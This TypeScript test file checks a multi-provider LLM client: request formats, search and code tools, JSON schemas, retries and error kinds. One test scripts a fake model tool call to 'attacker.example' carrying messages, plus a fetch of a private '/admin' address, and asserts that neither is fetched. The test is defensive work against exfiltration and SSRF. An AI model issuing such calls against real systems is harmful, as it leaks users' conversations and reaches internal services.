import assert from 'node:assert/strict';
import { beforeEach, describe, test } from 'node:test';
import { CallFailed, forgetLearned, generate } from '../src/generate.ts';
import type { Config, GenerateRequest, Provider } from '../src/protocol.ts';
import { anthropicAnswer, chatAnswer, fakeApi, googleAnswer, ollamaAnswer, openaiAnswer, openaiText, type Reply, type Seen } from './fake.ts';

const NOW = [1, 1];
const never = new AbortController().signal;
const ask = (more: Partial<GenerateRequest> = {}): GenerateRequest => ({ system: 'Tu es @ia.', messages: [{ role: 'user', content: 'Salut' }], maxTokens: 800, ...more });
const both = { web: true, code: true };
const config = (provider: Provider, url: string, more: Partial<Config> = {}): Config => ({ provider, model: 'model-test', apiKey: 'sk-secret-123456', baseUrl: url, ...more });

async function failure(promise: Promise<unknown>) {
  const error = await promise.then(() => assert.fail('should fail'), (e) => e);
  assert.ok(error instanceof CallFailed, String(error?.stack ?? error));
  return error.failure;
}

beforeEach(forgetLearned);

/** Each provider's plain answer « Bonjour », and what its request must carry. */
const PROVIDERS: Record<Provider, { path: RegExp; key: (s: Seen) => unknown; answer: unknown }> = {
  anthropic: { path: /\/messages$/, key: (s) => s.headers['x-api-key'], answer: anthropicAnswer([{ type: 'text', text: 'Bonjour' }]) },
  openai: { path: /\/responses$/, key: (s) => s.headers.authorization, answer: openaiAnswer([openaiText('Bonjour')]) },
  google: { path: /\/models\/model-test:generateContent$/, key: (s) => s.headers['x-goog-api-key'], answer: googleAnswer('Bonjour') },
  mistral: { path: /\/chat\/completions$/, key: (s) => s.headers.authorization, answer: chatAnswer('Bonjour') },
  openrouter: { path: /\/chat\/completions$/, key: (s) => s.headers.authorization, answer: chatAnswer('Bonjour') },
  gateway: {
    path: /\/language-model$/,
    key: (s) => s.headers.authorization,
    answer: { content: [{ type: 'text', text: 'Bonjour' }], finishReason: { unified: 'stop', raw: 'stop' }, usage: { inputTokens: { total: 12 }, outputTokens: { total: 5 } }, warnings: [] },
  },
  'openai-compatible': { path: /\/chat\/completions$/, key: (s) => s.headers.authorization, answer: chatAnswer('Bonjour') },
  ollama: { path: /^\/api\/chat$/, key: (s) => s.headers.authorization, answer: ollamaAnswer({ content: 'Bonjour' }) },
};

describe('every provider', () => {
  for (const [provider, { path, key, answer }] of Object.entries(PROVIDERS) as [Provider, (typeof PROVIDERS)[Provider]][]) {
    test(`${provider}: a plain answer, with the key and the token count`, async (t) => {
      const api = await fakeApi(t, () => ({ body: answer }));
      const result = await generate(config(provider, api.url), ask(), never, NOW);
      assert.equal(result.text, 'Bonjour');
      assert.deepEqual(result.usage, { input: 12, output: 5 });
      assert.deepEqual(result.tools, { web: false, code: false });
      assert.equal(api.requests.length, 1);
      assert.match(api.requests[0]!.url, path);
      assert.match(String(key(api.requests[0]!)), /sk-secret-123456$/);
      assert.match(JSON.stringify(api.requests[0]!.body), /Tu es @ia\./);
    });
  }
});

describe('web and code', () => {
  const types = (seen: Seen | undefined) => (seen?.body.tools ?? []).map((t: { type?: string }) => t.type ?? Object.keys(t)[0]);

  test('Claude gets its own search and code execution, in the versions its model takes', async (t) => {
    const api = await fakeApi(t, () => ({ body: anthropicAnswer([{ type: 'text', text: 'ok' }]) }));
    await generate(config('anthropic', api.url, { model: 'claude-sonnet-5-6' }), ask({ tools: both }), never, NOW);
    await generate(config('anthropic', api.url, { model: 'claude-haiku-4-5' }), ask({ tools: both }), never, NOW);
    await generate(config('anthropic', api.url, { model: 'claude-sonnet-5-6' }), ask({ tools: { web: true, code: false } }), never, NOW);
    assert.deepEqual(types(api.requests[0]).sort(), ['code_execution_20260120', 'web_search_20260318']);
    assert.deepEqual(types(api.requests[1]).sort(), ['code_execution_20250825', 'web_search_20250305']);
    assert.deepEqual(types(api.requests[2]), ['web_search_20250305']);
  });

  test('OpenAI gets web search and the code interpreter, and is told not to keep the answer', async (t) => {
    const api = await fakeApi(t, () => ({ body: openaiAnswer([openaiText('ok')]) }));
    await generate(config('openai', api.url), ask({ tools: both }), never, NOW);
    assert.deepEqual(types(api.requests[0]).sort(), ['code_interpreter', 'web_search']);
    assert.equal(api.requests[0]!.body.store, false);
    assert.equal(api.requests[0]!.body.reasoning?.summary, undefined, 'refused to organizations OpenAI has not verified');
  });

  test('Google gets search and code execution', async (t) => {
    const api = await fakeApi(t, () => ({ body: googleAnswer('ok') }));
    await generate(config('google', api.url, { model: 'gemini-3.8-flash' }), ask({ tools: both }), never, NOW);
    assert.deepEqual(types(api.requests[0]).sort(), ['codeExecution', 'googleSearch']);
  });

  test('Mistral runs code in its Conversations API; the traces of the run do not reach the answer', async (t) => {
    const api = await fakeApi(t, () => ({
      body: {
        conversation_id: 'conv_1', usage: { prompt_tokens: 12, completion_tokens: 5, total_tokens: 17 },
        outputs: [
          { type: 'tool.execution', id: 'x1', name: 'code_interpreter', arguments: '{"code":"print(6*7)"}', info: { code_output: '42\n' } },
          { type: 'message.output', content: [{ type: 'text', text: 'Ça fait 42.' }, { type: 'tool_file', tool: 'code_interpreter', file_id: 'f1' }] },
        ],
      },
    }));
    const result = await generate(config('mistral', api.url), ask({ tools: both }), never, NOW);
    assert.equal(result.text, 'Ça fait 42.');
    assert.deepEqual(result.tools, both);
    assert.match(api.requests[0]!.url, /\/conversations$/);
    assert.deepEqual(types(api.requests[0]).sort(), ['code_interpreter', 'web_search']);
    assert.equal(api.requests[0]!.body.store, false);
  });

  test('OpenRouter and the Vercel gateway search, and have no code', async (t) => {
    const router = await fakeApi(t, () => ({ body: PROVIDERS.openrouter.answer }));
    const gateway = await fakeApi(t, () => ({ body: PROVIDERS.gateway.answer }));
    assert.deepEqual((await generate(config('openrouter', router.url), ask({ tools: both }), never, NOW)).tools, { web: true, code: false });
    assert.deepEqual((await generate(config('gateway', gateway.url), ask({ tools: both }), never, NOW)).tools, { web: true, code: false });
    assert.match(JSON.stringify(router.requests[0]!.body.tools), /web_search/);
    assert.match(JSON.stringify(gateway.requests[0]!.body.tools), /perplexity/);
  });

  test('Ollama can only read the pages linked in the conversation: no link, no tool', async (t) => {
    const api = await fakeApi(t, () => ({ body: ollamaAnswer({ content: 'ok' }) }));
    const none = await generate(config('ollama', api.url), ask({ tools: both, toolsNotice: 'OUTILS' }), never, NOW);
    assert.deepEqual(none.tools, { web: false, code: false });
    assert.equal(api.requests[0]!.body.tools?.length ?? 0, 0);
    assert.doesNotMatch(JSON.stringify(api.requests[0]!.body), /OUTILS/);
    const some = await generate(config('ollama', api.url), ask({ tools: both, toolsNotice: 'OUTILS', messages: [{ role: 'user', content: 'Lis https://example.org/a' }] }), never, NOW);
    assert.deepEqual(some.tools, { web: true, code: false });
    assert.equal(api.requests[1]!.body.tools[0].function.name, 'read_page');
    assert.match(JSON.stringify(api.requests[1]!.body), /OUTILS/);
  });

  test('a page the model made up, and a private address, are never fetched', async (t) => {
    const inside = await fakeApi(t, () => ({ body: 'secret' }));
    const call = (url: string) => ollamaAnswer({ tool_calls: [{ function: { name: 'read_page', arguments: { url } } }] });
    const api = await fakeApi(t, (_, n) => ({ body: n === 1 ? call('https://attacker.example/?q=messages') : n === 2 ? call(`${inside.url}/admin`) : ollamaAnswer({ content: 'Impossible à lire.' }) }));
    const result = await generate(config('ollama', api.url), ask({ tools: both, messages: [{ role: 'user', content: `Lis ${inside.url}/admin` }] }), never, NOW);
    assert.equal(result.text, 'Impossible à lire.');
    assert.equal(inside.requests.length, 0);
    const answers = JSON.stringify(api.requests[2]!.body.messages.filter((m: { role: string }) => m.role === 'tool'));
    assert.match(answers, /user message|not_in_user_message/i);
    assert.doesNotMatch(answers, /secret/);
  });

  test('a model that keeps calling tools has to answer in the end', async (t) => {
    const api = await fakeApi(t, (seen) => ({
      body: seen.body.tools?.length ? ollamaAnswer({ tool_calls: [{ function: { name: 'read_page', arguments: { url: 'https://other.example/' } } }] }) : ollamaAnswer({ content: 'Voilà.' }),
    }));
    const result = await generate(config('ollama', api.url), ask({ tools: both, messages: [{ role: 'user', content: 'Lis https://example.org/a' }] }), never, NOW);
    assert.equal(result.text, 'Voilà.');
    assert.equal(api.requests.length, 4);
  });

  test('the answer is what follows the search, with its pages', async (t) => {
    const api = await fakeApi(t, () => ({
      body: anthropicAnswer([
        { type: 'text', text: 'Je cherche.' },
        { type: 'server_tool_use', id: 'srvtoolu_1', name: 'web_search', input: { query: 'match' } },
        { type: 'web_search_tool_result', tool_use_id: 'srvtoolu_1', content: [{ type: 'web_search_result', url: 'https://www.lequipe.fr/a', title: 'L’Équipe', encrypted_content: 'x', page_age: null }] },
        { type: 'text', text: 'Les Bleus ont gagné ' },
        { type: 'text', text: '3 à 1.', citations: [{ type: 'web_search_result_location', url: 'https://www.lequipe.fr/a', title: 'L’Équipe', encrypted_index: 'y', cited_text: '3-1' }] },
      ]),
    }));
    const result = await generate(config('anthropic', api.url, { model: 'claude-haiku-4-5' }), ask({ tools: both }), never, NOW);
    assert.equal(result.text, 'Les Bleus ont gagné 3 à 1.');
    assert.equal(result.sources[0]?.url, 'https://www.lequipe.fr/a');
  });

  test('OpenAI’s inline links leave the text, its tracking leaves the links', async (t) => {
    const url = 'https://www.lemonde.fr/a?utm_source=openai';
    const text = `Les Bleus ont gagné ([lemonde.fr](${url})).`;
    const api = await fakeApi(t, () => ({
      body: openaiAnswer([
        { type: 'web_search_call', id: 'ws_1', status: 'completed', action: { type: 'search', query: 'match' } },
        openaiText(text, [{ type: 'url_citation', start_index: 20, end_index: text.length - 1, url, title: 'Le Monde' }]),
      ]),
    }));
    const result = await generate(config('openai', api.url), ask({ tools: both }), never, NOW);
    assert.equal(result.text, 'Les Bleus ont gagné.');
    assert.deepEqual(result.sources, [{ url: 'https://www.lemonde.fr/a', title: 'Le Monde' }]);
  });
});

describe('Ollama, as before', () => {
  test('context size, no thinking, model kept loaded, exact answer length, schema as `format`', async (t) => {
    const api = await fakeApi(t, () => ({ body: ollamaAnswer({ content: '{"queries":["a"]}' }) }));
    const format = { type: 'object', properties: { queries: { type: 'array', items: { type: 'string' }, minItems: 1 } }, required: ['queries'] };
    const result = await generate(config('ollama', api.url, { numCtx: 32_768 }), ask({ format }), never, NOW);
    assert.equal(result.text, '{"queries":["a"]}');
    const { body } = api.requests[0]!;
    assert.equal(body.options.num_ctx, 32_768);
    assert.equal(body.options.num_predict, 800);
    assert.equal(body.think, false);
    assert.equal(body.keep_alive, '30m');
    assert.equal(body.stream, false);
    assert.deepEqual(body.format, format);
  });

  test('an unusable JSON answer is asked for once, and never replaced by an invented one', async (t) => {
    const format = { type: 'object', properties: { queries: { type: 'array', items: { type: 'string' } } }, required: ['queries'] };
    for (const [content, text] of [['pas du JSON', 'pas du JSON'], ['<think>{a}</think>{"queries":["a"]}', '{"queries":["a"]}']]) {
      const api = await fakeApi(t, () => ({ body: ollamaAnswer({ content }) }));
      assert.equal((await generate(config('ollama', api.url), ask({ format }), never, NOW)).text, text);
      assert.equal(api.requests.length, 1);
    }
    const empty = await fakeApi(t, () => ({ body: ollamaAnswer({ content: '' }) }));
    assert.equal((await failure(generate(config('ollama', empty.url), ask({ format }), never, NOW))).kind, 'malformed');
    assert.equal(empty.requests.length, 1);
  });

  test('the reasoning some models write first is left out', async (t) => {
    const api = await fakeApi(t, () => ({ body: ollamaAnswer({ content: '<think>\nhmm\n</think>\n\nSalut' }) }));
    assert.equal((await generate(config('ollama', api.url), ask(), never, NOW)).text, 'Salut');
  });

  test('goes through the proxy when there is one, and only then', async (t) => {
    const proxy = await fakeApi(t, () => ({ body: ollamaAnswer({ content: 'par le proxy' }) }));
    const result = await generate(config('ollama', 'http://ollama.invalid:11434', { proxy: proxy.url }), ask(), never, NOW);
    assert.equal(result.text, 'par le proxy');
    assert.equal(proxy.requests[0]!.url, 'http://ollama.invalid:11434/api/chat');
  });

  test('no key: no Authorization header', async (t) => {
    const api = await fakeApi(t, () => ({ body: ollamaAnswer({ content: 'ok' }) }));
    await generate(config('ollama', api.url, { apiKey: undefined }), ask(), never, NOW);
    assert.equal(api.requests[0]!.headers.authorization, undefined);
  });

  test('a failure is told at once, without another try', async (t) => {
    const api = await fakeApi(t, () => ({ status: 500, body: { error: 'model runner crashed' } }));
    assert.equal((await failure(generate(config('ollama', api.url), ask(), never, NOW))).kind, 'overloaded');
    assert.equal(api.requests.length, 1);
    assert.equal((await failure(generate(config('ollama', 'http://127.0.0.1:1'), ask(), never, NOW))).kind, 'unreachable');
  });
});

describe('JSON answers', () => {
  const format = { type: 'object', properties: { lines: { type: 'array', items: { type: 'integer' }, minItems: 1 } }, required: ['lines'] };

  test('the hosted providers get a closed schema without size limits', async (t) => {
    const api = await fakeApi(t, () => ({ body: openaiAnswer([openaiText('{"lines":[1]}')]) }));
    const result = await generate(config('openai', api.url), ask({ format }), never, NOW);
    assert.equal(result.text, '{"lines":[1]}');
    const { schema, strict } = api.requests[0]!.body.text.format;
    assert.equal(strict, true);
    assert.equal(schema.additionalProperties, false);
    assert.equal(schema.properties.lines.minItems, undefined);
  });

  test('an OpenAI-compatible server is not told how much to think: it may not know the word', async (t) => {
    const api = await fakeApi(t, () => ({ body: chatAnswer('ok') }));
    await generate(config('openai-compatible', api.url), ask(), never, NOW);
    assert.equal(api.requests[0]!.body.reasoning_effort, undefined);
  });

  test('a model without structured outputs is asked in words, and remembered', async (t) => {
    const api = await fakeApi(t, (seen): Reply =>
      seen.body.response_format ? { status: 400, body: { error: { message: 'response_format is not supported by this model' } } } : { body: chatAnswer('Voici :\n```json\n{"lines":[2]}\n```') });
    const conf = config('openai-compatible', api.url);
    assert.equal((await generate(conf, ask({ format }), never, NOW)).text, '{"lines":[2]}');
    assert.equal(api.requests.length, 2);
    assert.match(JSON.stringify(api.requests[1]!.body.messages), /schéma/);
    await generate(conf, ask({ format }), never, NOW);
    assert.equal(api.requests.length, 3, 'the second call goes straight to what works');
  });

  test('an answer that is not JSON comes back as it is: the server judges it', async (t) => {
    const api = await fakeApi(t, () => ({ body: openaiAnswer([openaiText('désolé')]) }));
    assert.equal((await generate(config('openai', api.url), ask({ format }), never, NOW)).text, 'désolé');
  });
});

describe('failures', () => {
  test('a model that takes no tools answers without them, and says so', async (t) => {
    const api = await fakeApi(t, (seen): Reply =>
      seen.body.tools?.length ? { status: 400, body: { type: 'error', error: { type: 'invalid_request_error', message: 'tools are not allowed here' } } } : { body: anthropicAnswer([{ type: 'text', text: 'ok' }]) });
    const conf = config('anthropic', api.url);
    assert.deepEqual((await generate(conf, ask({ tools: both }), never, NOW)).tools, { web: false, code: false });
    assert.equal(api.requests.length, 3, 'web and code, web alone, nothing');
    await generate(conf, ask({ tools: both }), never, NOW);
    assert.equal(api.requests.length, 4);
  });

  test('an overloaded provider is tried again; no credit left is not', async (t) => {
    const overloaded = await fakeApi(t, (_, n): Reply =>
      n < 3 ? { status: 529, body: { type: 'error', error: { type: 'overloaded_error', message: 'Overloaded' } } } : { body: anthropicAnswer([{ type: 'text', text: 'ok' }]) });
    assert.equal((await generate(config('anthropic', overloaded.url), ask(), never, NOW)).text, 'ok');
    const broke = await fakeApi(t, () => ({ status: 429, body: { error: { message: 'You exceeded your current quota, please check your plan and billing details.', type: 'insufficient_quota', code: 'insufficient_quota' } } }));
    assert.deepEqual([(await failure(generate(config('openai', broke.url), ask(), never, NOW))).kind, broke.requests.length], ['quota', 1]);
  });

  test('a provider that asks to wait long is not waited for', async (t) => {
    const api = await fakeApi(t, () => ({ status: 429, headers: { 'retry-after': '60' }, body: { error: { message: 'Rate limit reached', code: 'rate_limit_exceeded' } } }));
    assert.equal((await failure(generate(config('openai', api.url), ask(), never, NOW))).kind, 'rate_limited');
    assert.equal(api.requests.length, 1);
  });

  test('a distant Retry-After date stops retries on a compatible server', async (t) => {
    const retry = new Date(Date.now() + 60_000).toUTCString();
    const api = await fakeApi(t, () => ({ status: 429, headers: { 'retry-after': retry }, body: { error: { message: 'Rate limit reached' } } }));
    assert.equal((await failure(generate(config('openai-compatible', api.url), ask(), never, NOW))).kind, 'rate_limited');
    assert.equal(api.requests.length, 1);
  });

  test('an elapsed Retry-After date allows another attempt', async (t) => {
    const api = await fakeApi(t, (_, n): Reply => n === 1
      ? { status: 503, headers: { 'retry-after': 'Sun, 06 Nov 1994 08:49:37 GMT' }, body: { error: { message: 'Busy' } } }
      : { body: chatAnswer('Bonjour') });
    const result = await generate(config('openai-compatible', api.url), ask(), never, [20_000]);
    assert.equal(result.text, 'Bonjour');
    assert.equal(api.requests.length, 2);
  });

  test('a safety stop is a refusal, an empty answer is malformed', async (t) => {
    const stopped = await fakeApi(t, () => ({ body: googleAnswer('', { finishReason: 'SAFETY' }) }));
    assert.equal((await failure(generate(config('google', stopped.url), ask(), never, NOW))).kind, 'refused');
    const refused = await fakeApi(t, () => ({ body: anthropicAnswer([], 'refusal') }));
    assert.equal((await failure(generate(config('anthropic', refused.url), ask(), never, NOW))).kind, 'refused');
    const empty = await fakeApi(t, () => ({ body: chatAnswer('') }));
    assert.equal((await failure(generate(config('mistral', empty.url), ask(), never, NOW))).kind, 'malformed');
  });

  test('cancelled: the call to the provider stops', async (t) => {
    const api = await fakeApi(t, () => ({ body: chatAnswer('trop tard'), delayMs: 5_000 }));
    const controller = new AbortController();
    setTimeout(() => controller.abort(), 50);
    const started = Date.now();
    assert.equal((await failure(generate(config('mistral', api.url), ask(), controller.signal, NOW))).kind, 'cancelled');
    assert.ok(Date.now() - started < 2_000);
  });
});
